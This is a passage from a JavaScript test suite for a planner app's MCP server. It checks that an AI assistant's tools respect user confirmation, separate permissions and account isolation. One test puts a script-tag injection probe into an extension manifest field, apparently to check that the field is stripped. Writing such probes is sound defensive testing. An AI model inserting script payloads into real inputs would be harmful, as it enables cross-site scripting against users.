  assert.equal((await raw('GET', '/api/state', undefined, { Authorization: `Bearer ${token}` })).status, 401)
  assert.equal((await raw('POST', '/mcp', '{}', { 'Content-Type': 'application/json', Cookie: bob.cookie() })).status, 401, 'a browser session is not a connection')
  const init = await rpc(token, 'initialize', { protocolVersion: '2025-06-18', capabilities: {}, clientInfo: { name: 'test', version: '1' } })
  assert.equal(init.body.result.protocolVersion, '2025-06-18')
  assert.ok(init.body.result.capabilities.tools)
  assert.equal((await raw('POST', '/mcp', JSON.stringify({ jsonrpc: '2.0', method: 'notifications/initialized' }), { 'Content-Type': 'application/json', Authorization: `Bearer ${token}` })).status, 202)
  const names = (await rpc(token, 'tools/list', {})).body.result.tools.map((t) => t.name)
  for (const n of ['guide', 'list_extensions', 'open_extension', 'read_draft', 'write_draft', 'edit_draft', 'use_draft']) assert.ok(names.includes(n), n)
  assert.match((await tool(token, 'guide')).content[0].text, /lc-card/, 'the guide has the look kit')
  assert.match((await tool(token, 'list_extensions')).content[0].text, /alice\/habits|Installed/)

  // no workshop open: the draft waits for it
  const WATER = "export default { sdk: 1, title: 'Water', slots: { 'today.card': { mount(el) { el.innerHTML = '<div class=\"lc-card\">Water 0 / 8</div>' } } } }\n"
  const first = await tool(token, 'write_draft', { code: WATER, name: 'water' })
  assert.match(first.content[0].text, /isn't open/)

  // the workshop opens (server-sent events): it gets the waiting draft, then each new one, and reports its preview
  const events = []
  let push = () => {}
  const stream = await new Promise((resolve) => {
    const req = http.request(base + '/api/workshop/live', { headers: { Cookie: bob.cookie() } }, (res) => {
      let buf = ''
      res.on('data', (ch) => {
        buf += ch
        for (let i; (i = buf.indexOf('\n\n')) >= 0;) { const line = buf.slice(0, i); buf = buf.slice(i + 2); if (line.startsWith('data: ')) { events.push(JSON.parse(line.slice(6))); push() } }
      })
      resolve(req)
    })
    req.end()
  })
  const next = (type) => new Promise((resolve) => { const look = () => { const e = events.find((x) => x.type === type && !x.taken); if (e) { e.taken = true; resolve(e) } else push = look }; look() })
  const hello = await next('hello')
  assert.equal(hello.draft.code, WATER)
  assert.equal(hello.draft.slug, 'water')
  // the workshop previews what it got
  const preview = async (draft, result) => assert.equal((await bob('POST', '/api/workshop/live/result', { key: draft.key, result })).status, 200)
  await preview(hello.draft, { ok: true, errors: [], problems: [], manifest: { slots: ['today.card'], types: [] }, parts: [{ label: 'On Today', text: 'Water 0 / 8' }] })
  const read = (await tool(token, 'read_draft')).content[0].text
  assert.match(read, /Preview: works/)
  assert.match(read, /\[On Today\] Water 0 \/ 8/)

  // an edit shows up at once, and the tool answers with the preview of exactly that code
  const editing = tool(token, 'edit_draft', { old_text: '0 / 8', new_text: '0 / 10' })
  const changed = await next('draft')
  assert.match(changed.draft.code, /0 \/ 10/)
  await preview(changed.draft, { ok: false, errors: ['On Today: boom'], parts: [] })
  const edited = await editing
  assert.equal(edited.isError, true)
  assert.match(edited.content[0].text, /HAS ERRORS[\s\S]*boom/)
  assert.equal((await tool(token, 'edit_draft', { old_text: 'not there', new_text: 'x' })).isError, true)
  assert.equal((await tool(token, 'use_draft')).isError, true, 'not while it has errors')

  // the person edits by hand: Claude reads their version
  const mine = WATER.replace('0 / 8', '0 / 12')
  await bob('POST', '/api/workshop/live/draft', { code: mine, slug: 'water' })
  const theirs = (await tool(token, 'read_draft', { files: true })).content[0].text
  assert.match(theirs, /0 \/ 12/)
  assert.match(theirs, /changed by the person/)
  await bob('POST', '/api/workshop/live/result', { key: (await bob('POST', '/api/workshop/live/draft', { code: mine, slug: 'water' })).body.key, result: { ok: true } })
  assert.equal((await tool(token, 'use_draft')).isError, undefined)
  assert.ok((await next('use')), 'the workshop is asked to go to the confirmation page')

  // other accounts never see it
  const other = await tokenOf(alice)
  assert.match((await tool(other, 'read_draft')).content[0].text, /No draft yet/)
  assert.equal((await tool(other, 'use_draft')).isError, true)
  stream.destroy()
})

/** Server-sent events from `p` for client `c`: next(type) resolves with the next event of that type. */
function sse(c, p) {
  const events = []
  let wake = () => {}
  const req = http.request(base + p, { headers: { Cookie: c.cookie() } }, (res) => {
    let buf = ''
    res.on('data', (ch) => {
      buf += ch
      for (let i; (i = buf.indexOf('\n\n')) >= 0;) { const line = buf.slice(0, i); buf = buf.slice(i + 2); if (line.startsWith('data: ')) { events.push(JSON.parse(line.slice(6))); wake() } }
    })
  })
  req.end()
  const next = (type) => new Promise((resolve) => { const look = () => { const e = events.find((x) => x.type === type && !x.taken); if (e) { e.taken = true; resolve(e) } else wake = look }; look() })
  return { next, close: () => req.destroy() }
}
async function mcpToken(c) {
  const done = await confirm(c, 'do=claude')
  return /Bearer (lct_[^&"\s]+)/.exec(done.text)[1]
}
async function mcpTool(tok, name, args = {}) {
  const r = await raw('POST', '/mcp', JSON.stringify({ jsonrpc: '2.0', id: 1, method: 'tools/call', params: { name, arguments: args } }), { 'Content-Type': 'application/json', Authorization: `Bearer ${tok}` })
  return JSON.parse(r.text).result
}

test('managing extensions over MCP: search, install with your click, switch, remove, publish, edit the listing', async () => {
  const ann = client(); const ben = client(); const cal = client()
  for (const [c, e] of [[ann, 'mgmt-ann'], [ben, 'mgmt-ben'], [cal, 'mgmt-cal']]) await c('POST', '/api/auth/signup', { email: `${e}@x.test`, password: 'pw-mgmt-1234' })
  const tea = await ann('POST', '/api/registry/publish', { name: 'tea', code: CODE.replace("title: 'Habits'", "title: 'Tea'").replaceAll('habits.', 'tea.'), visibility: 'public', changelog: 'First brew', manifest: { title: 'Tea', description: 'Cups of tea' } })
  assert.equal(tea.status, 201)
  const tok = await mcpToken(ben)
  const t = async (name, args) => { const r = await mcpTool(tok, name, args); return { ...r, text: r.content[0].text } }

  assert.match((await t('search_extensions', { query: 'tea' })).text, /mgmt-ann\/tea 0\.1\.0: Tea: Cups of tea \(by mgmt-ann/)
  const info = (await t('extension_info', { name: 'mgmt-ann/tea' })).text
  assert.match(info, /Not installed/)
  assert.match(info, /0\.1\.0: First brew/)

  // installing waits for the person: the request reaches every open console page; they confirm on the trusted page
  const page = sse(ben, '/api/live')
  await page.next('hello')
  const installing = t('install_extension', { name: 'mgmt-ann/tea' })
  const asked = await page.next('ask')
  assert.equal(asked.kind, 'install')
  assert.match(asked.text, /Install Tea \(mgmt-ann\/tea\) 0\.1\.0/)
  assert.equal((await ben('GET', '/api/plugins/installed')).body.plugins.length, 0, 'nothing installed before the click')
  await confirm(ben, new URLSearchParams({ do: 'install', ...asked.params }).toString())
  assert.match((await installing).text, /Done: they confirmed/)
  assert.match((await t('install_extension', { name: 'mgmt-ann/tea' })).text, /already installed/)

  // switching off and removing happen at once (and the console pages hear about it); switching on asks
  assert.match((await t('switch_extension', { name: 'mgmt-ann/tea', on: false })).text, /Switched off/)
  assert.match((await page.next('changed')).text, /switched off Tea/)
  assert.equal((await ben('GET', '/api/plugins/installed')).body.plugins[0].enabled, false)
  page.close()
  const noPage = await t('switch_extension', { name: 'mgmt-ann/tea', on: true })
  assert.match(noPage.text, /No Life Console page is open[\s\S]*\/trust\?do=toggle&pkg=mgmt-ann%2Ftea&on=1/)
  assert.equal((await ben('GET', '/api/plugins/installed')).body.plugins[0].enabled, false, 'still off until they confirm')
  assert.match((await t('remove_extension', { name: 'mgmt-ann/tea' })).text, /Removed/)
  assert.equal((await ben('GET', '/api/plugins/installed')).body.plugins.length, 0)
  assert.equal((await t('remove_extension', { name: 'mgmt-ann/tea' })).isError, true)

  // publishing the workshop's draft: only one that previews without errors
  assert.equal((await t('publish_extension', {})).isError, true, 'no draft yet')
  const code = "export default { sdk: 1, title: 'Steps', slots: { 'today.card': { mount(el) { el.textContent = '0 steps' } } } }\n"
  const workshop = sse(ben, '/api/workshop/live')
  await workshop.next('hello')
  const writing = t('write_draft', { code, name: 'steps' })
  const d = (await workshop.next('draft')).draft
  await ben('POST', '/api/workshop/live/result', { key: d.key, result: { ok: true, manifest: { title: 'Steps', description: 'Count steps', icon: 'directions_walk', slots: ['today.card'] } } })
  await writing
  const pub = await t('publish_extension', { changelog: 'First' })
  assert.match(pub.text, /Published mgmt-ben\/steps 0\.1\.0 \(private\)/)
  workshop.close()
  assert.equal((await cal('GET', '/api/registry/plugins/mgmt-ben/steps')).status, 404, 'private: others never see it')
  assert.match((await t('update_listing', { name: 'mgmt-ben/steps', title: 'Step counter', visibility: 'public' })).text, /Step counter · public/)
  assert.equal((await cal('GET', '/api/registry/plugins/mgmt-ben/steps')).body.title, 'Step counter')
  assert.equal((await t('update_listing', { name: 'mgmt-ann/tea', title: 'Mine now' })).isError, true, "someone else's listing")
  assert.match((await t('like_extension', { name: 'mgmt-ann/tea' })).text, /Liked mgmt-ann\/tea \(1 likes\)/)
})

test('planner over MCP: a separate permission on the trusted page, read today, add and change tasks, never other accounts', async () => {
  const dee = client(); const eve = client()
  for (const [c, e] of [[dee, 'plan-dee'], [eve, 'plan-eve']]) await c('POST', '/api/auth/signup', { email: `${e}@x.test`, password: 'pw-plan-1234' }, OWN_IP)
  const day = new Date().toISOString().slice(0, 10)
  const state = { schemaVersion: 2, settings: { timezone: 'UTC' }, todos: [
    { id: 'T-101', title: 'Write the abstract', timeMin: 45, done: false, priority: 2, scheduled: { date: day, start: '09:00' } },
    { id: 'T-102', title: 'Thesis chapter', done: false, scheduled: null },
    { id: 'T-103', title: 'Outline', done: false, parent: 'T-102', scheduled: null },
  ], timeBlocks: [{ id: 'B-1', date: day, start: '13:00', end: '14:00', title: 'Lab meeting', category: 'research' }], deadlines: [], plans: [] }
  assert.equal((await dee('PUT', '/api/state', { state, baseVersion: 0 })).status, 200)
  const tok = await mcpToken(dee)
  const t = async (name, args) => { const r = await mcpTool(tok, name, args); return { ...r, text: r.content[0].text } }

  // the workshop connection alone can't see the planner: the tool says where to ask
  const denied = await t('today')
  assert.equal(denied.isError, true)
  assert.match(denied.text, /separate permission[\s\S]*\/trust\?do=claude-planner/)
  assert.equal((await t('add_task', { title: 'x' })).isError, true)
  // no Claude connection yet: nothing to add access to
  assert.match((await eve('GET', '/trust?do=claude-planner', undefined, NAV)).text, /Connect Claude first/)

  const page = await dee('GET', '/trust?do=claude-planner', undefined, NAV)
  assert.match(page.text, /sends them to Anthropic/)
  await confirm(dee, 'do=claude-planner')
  const today = await t('today')
  assert.match(today.text, /T-101 Write the abstract \([^)]*09:00/)
  assert.match(today.text, /13:00-14:00 Lab meeting/)
  assert.match((await t('find_in_planner', { query: 'thesis' })).text, /T-102 Thesis chapter[^\n]*has subtasks/)

  const added = await t('add_task', { title: 'Email supervisor', date: day, start: '16:30', minutes: 15 })
  assert.equal(added.isError, undefined, added.text)
  assert.match(added.text, /T-104 Email supervisor/)
  assert.match((await t('change_task', { id: 'T-101', done: true })).text, /T-101[^\n]*done/)
  assert.match((await t('add_deadline', { title: 'Conference paper', due: `${day}T18:00` })).text, /DL-1 Conference paper/)
  assert.match((await t('add_deadline', { title: 'Old form', due: '2020-01-01' })).text, /DL-2 Old form/)
  const after = (await t('today')).text
  assert.match(after, /Deadlines passed, not marked done:\n- DL-2 Old form/)
  assert.doesNotMatch(after.split('Deadlines in the next 14 days:')[1], /Old form/, 'a passed deadline is not listed as coming up')
  // bad input and containers are refused, and nothing is written
  assert.equal((await t('change_task', { id: 'T-102', done: true })).isError, true, 'a task with subtasks is done when they are')
  assert.equal((await t('add_task', { title: 'Bad', date: 'tomorrow' })).isError, true)
  assert.equal((await t('change_task', { id: 'T-999', done: true })).isError, true)
  const doc = (await dee('GET', '/api/state')).body
  assert.equal(doc.state.todos.length, 4)
  assert.equal(doc.state.todos.find((x) => x.id === 'T-101').done, true)
  assert.equal(doc.state.todos.find((x) => x.id === 'T-102').done, false)
  assert.equal(doc.state.deadlines[0].due, `${day}T18:00`)
  assert.equal(doc.device, 'Claude')

  // planner access still opens only /mcp, never the rest of the API
  assert.equal((await raw('GET', '/api/state', undefined, { Authorization: `Bearer ${tok}` })).status, 401)
  // another account's token sees its own (empty) planner, never this one
  const evesTok = await mcpToken(eve)
  await confirm(eve, 'do=claude-planner')
  assert.doesNotMatch((await mcpTool(evesTok, 'find_in_planner', { query: '' })).content[0].text, /Email supervisor/)

  // switching it off, or connecting Claude again, takes planner access away
  await confirm(dee, 'do=claude-planner-off')
  assert.equal((await t('today')).isError, true)
  assert.equal((await t('list_extensions')).isError, undefined, 'the workshop keeps working')
  await confirm(dee, 'do=claude-planner')
  const fresh = await mcpToken(dee)
  assert.equal((await mcpTool(fresh, 'today')).isError, true, 'a new connection starts without planner access')
})

test("an extension's data over MCP: read and change its own records with planner access, nothing else", async () => {
  const gil = client()
  await gil('POST', '/api/auth/signup', { email: 'extdata-gil@x.test', password: 'pw-extdata-1234' }, OWN_IP)
  const pub = await gil('POST', '/api/registry/publish', { name: 'pots', code: CODE.replace("title: 'Habits'", "title: 'Pots'").replaceAll('habits.', 'pots.'), visibility: 'private', manifest: { title: 'Pots' } })
  assert.equal(pub.status, 201, JSON.stringify(pub.body))
  const handle = (await gil('GET', '/api/auth/me')).body.user.handle
  const pkg = `${handle}/pots`
  const state = { schemaVersion: 2, settings: { timezone: 'UTC' }, todos: [], deadlines: [], plans: [], relations: [], entities: [
    { id: 'p1', type: 'pots.Pot', by: pkg, title: 'House', until: '2032-04-01', lump: null, createdAt: 'x', updatedAt: 'x' },
    { id: 'p2', type: 'pots.Pot', by: pkg, title: 'Retirement', until: '2058-05-13', createdAt: 'x', updatedAt: 'x' },
    { id: 'o1', type: 'other.Thing', by: 'someone/other', title: 'Not yours', createdAt: 'x', updatedAt: 'x' },
  ] }
  assert.equal((await gil('PUT', '/api/state', { state, baseVersion: 0 })).status, 200)
  const tok = await mcpToken(gil)
  const t = async (name, args) => { const r = await mcpTool(tok, name, args); return { ...r, text: r.content[0].text } }

  // planner permission first, and only for an installed extension
  assert.match((await t('extension_data', { name: pkg })).text, /separate permission/)
  await confirm(gil, 'do=claude-planner')
  assert.match((await t('extension_data', { name: pkg })).text, /isn't installed/)
  await confirm(gil, `do=install&pkg=${pkg}&hash=${pub.body.hash}`)

  const read = (await t('extension_data', { name: pkg })).text
  assert.match(read, /2 records \(pots\.Pot 2\)/)
  assert.deepEqual(JSON.parse(/pots\.Pot\/p1 (\{.*\})/.exec(read)[1]), { title: 'House', until: '2032-04-01', lump: null })
  assert.doesNotMatch(read, /Not yours/, "another extension's records stay out")
  assert.match((await t('extension_data', { name: pkg, type: 'Pot' })).text, /2 records/)

  const changed = await t('change_extension_data', { name: pkg, changes: [
    { op: 'update', ref: 'pots.Pot/p1', fields: { lump: 1500000, id: 'hijack', by: 'x' } },
    { op: 'update', ref: 'pots.Pot/p2', fields: { until: '2058-05-13', title: 'Sixties' } },
    { op: 'create', type: 'Pot', fields: { title: 'Fun' } },
  ] })
  assert.equal(changed.isError, undefined, changed.text)
  assert.match(changed.text, /Changed pots\.Pot\/p1[^\n]*"lump":1500000/)
  assert.match(changed.text, /Created pots\.Pot\/[a-z0-9]{12} \{"title":"Fun"\}/)

  // all or none: one bad change and nothing is written
  for (const changes of [
    [{ op: 'update', ref: 'pots.Pot/p1', fields: { lump: 1 } }, { op: 'update', ref: 'other.Thing/o1', fields: { title: 'Mine now' } }],
    [{ op: 'create', type: 'other.Thing', fields: {} }],
    [{ op: 'update', ref: 'pots.Pot/nope', fields: { a: 1 } }],
    [{ op: 'delete', ref: 'other.Thing/o1' }],
    [{ op: 'explode' }],
  ]) assert.equal((await t('change_extension_data', { name: pkg, changes })).isError, true, JSON.stringify(changes))

  const doc = (await gil('GET', '/api/state')).body
  const ents = doc.state.entities
  assert.equal(doc.device, 'Claude')
  const p1 = ents.find((r) => r.id === 'p1')
  assert.equal(p1.lump, 1500000)
  assert.equal(p1.by, pkg, 'id, type and by never change')
  assert.equal(ents.find((r) => r.id === 'p2').title, 'Sixties')
  assert.equal(ents.find((r) => r.id === 'o1').title, 'Not yours')
  const fun = ents.find((r) => r.title === 'Fun')
  assert.equal(fun.by, pkg)
  assert.equal(fun.type, 'pots.Pot')

  // delete only its own; null removes a field
  assert.match((await t('change_extension_data', { name: pkg, changes: [{ op: 'delete', ref: `pots.Pot/${fun.id}` }, { op: 'update', ref: 'pots.Pot/p1', fields: { lump: null } }] })).text, /Deleted pots\.Pot/)
  const after = (await gil('GET', '/api/state')).body.state.entities
  assert.equal(after.length, 3)
  assert.equal('lump' in after.find((r) => r.id === 'p1'), false)

  // switching planner access off closes these too
  await confirm(gil, 'do=claude-planner-off')
  assert.equal((await t('extension_data', { name: pkg })).isError, true)
})

test("an extension's links, notes for agents and files over MCP", async () => {
  const hal = client()
  await hal('POST', '/api/auth/signup', { email: 'extlinks-hal@x.test', password: 'pw-extlinks-1234' }, OWN_IP)
  const notes = 'lab.Q {title}: link Q partOf lab.P'
  const pub = await hal('POST', '/api/registry/publish', { name: 'lab', code: CODE.replace("title: 'Habits'", "title: 'Lab'").replaceAll('habits.', 'lab.'), visibility: 'private', manifest: { title: 'Lab', agents: notes } })
  assert.equal(pub.status, 201, JSON.stringify(pub.body))
  const pkg = `${(await hal('GET', '/api/auth/me')).body.user.handle}/lab`
  const state = { schemaVersion: 2, settings: { timezone: 'UTC' }, todos: [{ id: 'T-7', title: 'Run it', done: false }], deadlines: [], plans: [{ id: 'SP-01', title: 'PhD', psgs: [], sigs: [] }], relations: [], entities: [
    { id: 'p1', type: 'lab.P', by: pkg, title: 'Project', createdAt: 'x', updatedAt: 'x' },
    { id: 'o1', type: 'other.Thing', by: 'someone/other', title: 'Not yours', createdAt: 'x', updatedAt: 'x' },
  ] }
  assert.equal((await hal('PUT', '/api/state', { state, baseVersion: 0 })).status, 200)
  await confirm(hal, `do=install&pkg=${pkg}&hash=${pub.body.hash}`)
  const tok = await mcpToken(hal)
  await confirm(hal, 'do=claude-planner')
  const t = async (name, args) => { const r = await mcpTool(tok, name, args); return { ...r, text: r.content[0].text } }

  assert.match((await t('extension_data', { name: pkg })).text, /Notes from .*\nlab\.Q \{title\}: link Q partOf lab\.P/, "the extension's notes come first")

  // create and link in one call; a todo and a plan by their usual ids
  const made = await t('change_extension_data', { name: pkg, changes: [
    { op: 'create', type: 'Q', as: 'q', fields: { title: 'Why?' } },
    { op: 'link', from: '$q', link: 'partOf', to: 'lab.P/p1' },
    { op: 'link', from: 'core.Todo/T-7', link: 'serves', to: '$q' },
    { op: 'link', from: 'lab.P/p1', link: 'serves', to: 'core.Plan/SP-01' },
  ] })
  assert.equal(made.isError, undefined, made.text)
  let doc = (await hal('GET', '/api/state')).body.state
  const q = doc.entities.find((r) => r.title === 'Why?')
  const uid = doc.todos[0].uid
  assert.ok(uid, 'the todo got a stable uid')
  assert.deepEqual(doc.relations.map((l) => `${l.s} ${l.p} ${l.o} ${l.by}`).sort(), [
    `core.Todo/~${uid} serves lab.Q/${q.id} ${pkg}`, `lab.P/p1 serves core.Plan/~${doc.plans[0].uid} ${pkg}`, `lab.Q/${q.id} partOf lab.P/p1 ${pkg}`,
  ].sort())
  const read = (await t('extension_data', { name: pkg })).text
  assert.match(read, new RegExp(`lab\\.Q/${q.id} .*links: partOf→lab\\.P/p1, serves←core\\.Todo/T-7`), read)

  // links need one end of its own, a known link, records that exist; all or none
  for (const changes of [
    [{ op: 'link', from: 'core.Todo/T-7', link: 'serves', to: 'core.Plan/SP-01' }],
    [{ op: 'link', from: 'lab.P/p1', link: 'owns', to: 'lab.P/p1' }],
    [{ op: 'link', from: 'lab.P/p1', link: 'about', to: 'other.Thing/o1' }],
    [{ op: 'link', from: 'lab.P/p1', link: 'about', to: 'core.Todo/T-404' }],
    [{ op: 'create', type: 'Q', fields: { title: 'Ghost' } }, { op: 'link', from: '$nope', link: 'partOf', to: 'lab.P/p1' }],
  ]) assert.equal((await t('change_extension_data', { name: pkg, changes })).isError, true, JSON.stringify(changes))
  assert.equal((await hal('GET', '/api/state')).body.state.entities.some((r) => r.title === 'Ghost'), false)

  // unlink, and deleting a record takes its links
  assert.match((await t('change_extension_data', { name: pkg, changes: [{ op: 'unlink', from: 'lab.P/p1', link: 'serves', to: 'core.Plan/SP-01' }] })).text, /Unlinked/)
  await t('change_extension_data', { name: pkg, changes: [{ op: 'delete', ref: `lab.Q/${q.id}` }] })
  doc = (await hal('GET', '/api/state')).body.state
  assert.deepEqual(doc.relations, [])

  // files: upload as the extension would, then list
  const png = Buffer.from('89504e470d0a1a0a', 'hex').toString('base64')
  assert.match((await t('add_extension_file', { name: pkg, file_name: 'fig.png', data: png })).text, /Saved fig\.png \(image\/png, 8 bytes, sha256 [0-9a-f]{64}\) as file \S+\./)
  assert.match((await t('add_extension_file', { name: pkg, file_name: 'acc.csv', text: 'a,b\n1,2\n' })).text, /text\/csv/)
  const listed = (await t('extension_files', { name: pkg })).text
  assert.match(listed, /^2 files/)
  assert.match(listed, /fig\.png \(image\/png, 8 bytes, sha256 [0-9a-f]{12}…, NOT USED by any record\)/)
  assert.equal((await t('add_extension_file', { name: 'someone/else', file_name: 'x.txt', text: 'x' })).isError, true)
  await confirm(hal, 'do=claude-planner-off')
  assert.equal((await t('extension_files', { name: pkg })).isError, true, 'files need planner access too')
})

test("an extension's brief over MCP: labels, today's line, labels as refs, append to a log", async () => {
  const ivy = client()
  await ivy('POST', '/api/auth/signup', { email: 'brief-ivy@x.test', password: 'pw-brief-1234' }, OWN_IP)
  const brief = { title: 'Lab', levels: [{ type: 'lab.P', prefix: 'RP' }, { type: 'lab.X', prefix: 'EX', title: 'experiments', status: 'status', closed: ['done'], due: 'due', log: 'log', fields: { hypothesis: 'hypothesis' } }] }
  const pub = await ivy('POST', '/api/registry/publish', { name: 'lab', code: CODE.replace("title: 'Habits'", "title: 'Lab'").replaceAll('habits.', 'lab.'), visibility: 'private', manifest: { title: 'Lab', brief: { ...brief, evil: '<script>' } } })
  assert.equal(pub.status, 201, JSON.stringify(pub.body))
  const pkg = `${(await ivy('GET', '/api/auth/me')).body.user.handle}/lab`
  const soon = new Date(Date.now() + 2 * 864e5).toISOString().slice(0, 10)
  const state = { schemaVersion: 2, settings: { timezone: 'UTC' }, todos: [], deadlines: [], plans: [], entities: [
    { id: 'p1', type: 'lab.P', by: pkg, title: 'Hubness', order: 1, createdAt: 'a', updatedAt: 'a' },
    { id: 'x1', type: 'lab.X', by: pkg, title: 'Sweep layers', status: 'running', due: soon, hypothesis: 'rises late', order: 1, createdAt: 'a', updatedAt: 'a' },
    { id: 'x2', type: 'lab.X', by: pkg, title: 'Old run', status: 'done', order: 2, createdAt: 'a', updatedAt: 'a' },
  ], relations: [{ id: 'r1', s: 'lab.X/x1', p: 'partOf', o: 'lab.P/p1', by: pkg }, { id: 'r2', s: 'lab.X/x2', p: 'partOf', o: 'lab.P/p1', by: pkg }] }
  assert.equal((await ivy('PUT', '/api/state', { state, baseVersion: 0 })).status, 200)
  await confirm(ivy, `do=install&pkg=${pkg}&hash=${pub.body.hash}`)
  const tok = await mcpToken(ivy)
  await confirm(ivy, 'do=claude-planner')
  const t = async (name, args) => { const r = await mcpTool(tok, name, args); return { ...r, text: r.content[0].text } }

  assert.match((await t('list_extensions')).text, /has a brief: extension_brief/)
  assert.match((await t('today')).text, new RegExp(`In extensions:\\n- Lab: 1 open, 1 due within a week; next RP-01 EX1 "Sweep layers" in 2d \\(extension_brief name: '${pkg}'\\)`))
  const b = (await t('extension_brief', { name: pkg })).text
  assert.match(b, /Open experiments \(soonest due first\):\n- RP-01 EX1 Sweep layers: running, due/)
  assert.match(b, /hypothesis: rises late/)
  assert.match(b, /… 1 closed with nothing recorded \(all: true shows them\)/)
  assert.match((await t('extension_brief', { name: pkg, all: true })).text, /EX2 #\w+ Old run \(done\)/)
  assert.match((await t('extension_brief', { name: pkg, item: 'EX1' })).text, /^# RP-01 EX1 Sweep layers\nref lab\.X\/x1/)
  assert.equal((await t('extension_brief', { name: pkg, item: 'EX9' })).isError, true)

  const ch = await t('change_extension_data', { name: pkg, changes: [
    { op: 'append', ref: 'EX1', field: 'log', text: 'Ran layers 1-16' },
    { op: 'append', ref: 'RP-01 EX1', field: 'log', text: 'Ran layers 17-32' },
    { op: 'update', ref: 'EX1', fields: { status: 'analysing' } },
  ] })
  assert.equal(ch.isError, undefined, ch.text)
  const x1 = (await ivy('GET', '/api/state')).body.state.entities.find((r) => r.id === 'x1')
  assert.deepEqual(x1.log.map((e) => e.text), ['Ran layers 17-32', 'Ran layers 1-16'], 'newest first')
  assert.equal(x1.status, 'analysing')
  assert.match((await t('extension_brief', { name: pkg, item: 'EX1' })).text, /Log \(newest first\):\n- \S+ \S+ Ran layers 17-32/)
  assert.equal((await t('change_extension_data', { name: pkg, changes: [{ op: 'append', ref: 'EX1', field: 'title', text: 'x' }] })).isError, true, "a field that isn't a list")
})

test('Research lab over MCP: local files by upload link, results in one step, read back, labels on create, backdated logs, a plan in full', async () => {
  const { BRIEF } = await import('../extensions/lab/agents.js')
  const jo = client()
  await jo('POST', '/api/auth/signup', { email: 'lab-jo@x.test', password: 'pw-labjo-1234' }, OWN_IP)
  const pub = await jo('POST', '/api/registry/publish', { name: 'lab', code: CODE.replace("title: 'Habits'", "title: 'Lab'").replaceAll('habits.', 'lab.'), visibility: 'private', manifest: { title: 'Lab', brief: BRIEF } })
  assert.equal(pub.status, 201, JSON.stringify(pub.body))
  const pkg = `${(await jo('GET', '/api/auth/me')).body.user.handle}/lab`
  const E = (id, type, f) => ({ id, type: `lab.${type}`, by: pkg, createdAt: 'a', updatedAt: 'a', order: 1, ...f })
  const state = { schemaVersion: 2, settings: { timezone: 'UTC' }, todos: [{ id: 'T-3', title: 'Write intro', links: ['PAPER'], priority: 2, done: false }], deadlines: [{ id: 'DL-1', title: 'ACL', due: '2027-02-15T23:59', source: 'PAPER', done: false }],
    plans: [{ id: 'SP-01', planNo: 'SP-01', title: 'PhD year 2', status: 'active', health: 'On-track', intent: 'Publish the cutoff study', vision: '', psgs: [{ no: 'PAPER', name: 'ACL paper', priority: 1, timeBound: '2027-02-15', status: 'doing', indicators: 'Submitted' }], sigs: [{ no: 'EXPS', psg: 'PAPER', name: 'Experiments done', criteria: 'All RQs answered', timeBound: '2027-01-10', status: 'doing', pct: 30, deps: [] }], checkEveryDays: 7, checkLog: [], events: [{ sym: '■', event: 'Deadline', date: '2027-02-15' }] }],
    entities: [E('p1', 'Project', { title: 'Cutoffs', stage: 'active' }), E('q1', 'Question', { title: 'Does the cutoff matter?', status: 'testing' }), E('x1', 'Experiment', { title: 'Sliding cutoff', status: 'running' })],
    relations: [{ id: 'r1', s: 'lab.Question/q1', p: 'partOf', o: 'lab.Project/p1', by: pkg }, { id: 'r2', s: 'lab.Experiment/x1', p: 'partOf', o: 'lab.Question/q1', by: pkg }] }
  assert.equal((await jo('PUT', '/api/state', { state, baseVersion: 0 })).status, 200)
  await confirm(jo, `do=install&pkg=${pkg}&hash=${pub.body.hash}`)
  const tok = await mcpToken(jo)
  await confirm(jo, 'do=claude-planner')
  const t = async (name, args) => { const r = await mcpTool(tok, name, args); return { ...r, text: r.content[0].text } }
  const doc = async () => (await jo('GET', '/api/state')).body.state

  // a local file: the tool answers with a curl command; the bytes go to the link, never through the agent
  const { loadSharp } = await import('../server/files.mjs')
  const sharp = await loadSharp()
  const PNG = sharp ? await sharp({ create: { width: 40, height: 30, channels: 3, background: '#c33' } }).png().toBuffer() : Buffer.from('89504e470d0a1a0a0000000d4948445200000001000000010806000000', 'hex')
  const sha = crypto.createHash('sha256').update(PNG).digest('hex')
  const asked = await t('add_result', { name: pkg, under: 'EX1.1', path: '$DATA_DIR/35_sliding_cutoff/analysis/js_by_cutoff.png', caption: 'JS divergence by cutoff', label: 'Figure 35.1', answers: ['RQ1'], commit: 'f373955', command: 'python analyse.py' })
  assert.equal(asked.isError, undefined, asked.text)
  assert.match(asked.text, /curl -sS -T "\$DATA_DIR\/35_sliding_cutoff\/analysis\/js_by_cutoff\.png" '[^']+\/api\/files\/upload\/[A-Za-z0-9_-]{32}'/)
  const link = /'[^']*(\/api\/files\/upload\/[A-Za-z0-9_-]{32})'/.exec(asked.text)[1]
  assert.equal((await raw('GET', link)).status, 405)
  const sent = await raw('PUT', link, PNG)
  assert.equal(sent.status, 201, sent.text)
  assert.match(sent.text, new RegExp(`Saved js_by_cutoff\\.png: ${PNG.length} bytes, sha256 ${sha}, file \\S+\\.`))
  assert.match(sent.text, /Recorded as RP-01 EX1\.1 Figure 1 \(ref lab\.Evidence\/\w+\), answering RP-01 RQ1\./)
  // a retry (after a reset) is safe: the same file, the same record
  const again = await raw('PUT', link, PNG)
  assert.equal(again.status, 200, again.text)
  assert.match(again.text, /Already saved[\s\S]*Already recorded as RP-01 EX1\.1 Figure 1/)
  let d = await doc()
  const evs = d.entities.filter((r) => r.type === 'lab.Evidence')
  assert.equal(evs.length, 1)
  assert.deepEqual({ ...evs[0], id: 0, createdAt: 0, updatedAt: 0, fileId: !!evs[0].fileId }, { id: 0, type: 'lab.Evidence', by: pkg, createdAt: 0, updatedAt: 0, fileId: true, name: 'js_by_cutoff.png', mime: 'image/png', size: PNG.length, sha256: sha, title: 'JS divergence by cutoff', kind: 'figure', label: 'Figure 35.1', source: '$DATA_DIR/35_sliding_cutoff/analysis/js_by_cutoff.png', commit: 'f373955', command: 'python analyse.py' })
  assert.ok(d.relations.some((l) => l.s === `lab.Evidence/${evs[0].id}` && l.p === 'supports' && l.o === 'lab.Question/q1'))
  assert.equal((await raw('PUT', '/api/files/upload/' + 'x'.repeat(32), PNG)).status, 404, 'an unknown link')
  // bytes that aren't the named file are refused
  const checked = await t('add_extension_file', { name: pkg, path: '/tmp/a.png', sha256: '0'.repeat(64) })
  assert.equal((await raw('PUT', /'[^']*(\/api\/files\/upload\/[A-Za-z0-9_-]{32})'/.exec(checked.text)[1], PNG)).status, 422)
  // several files at once: one command each
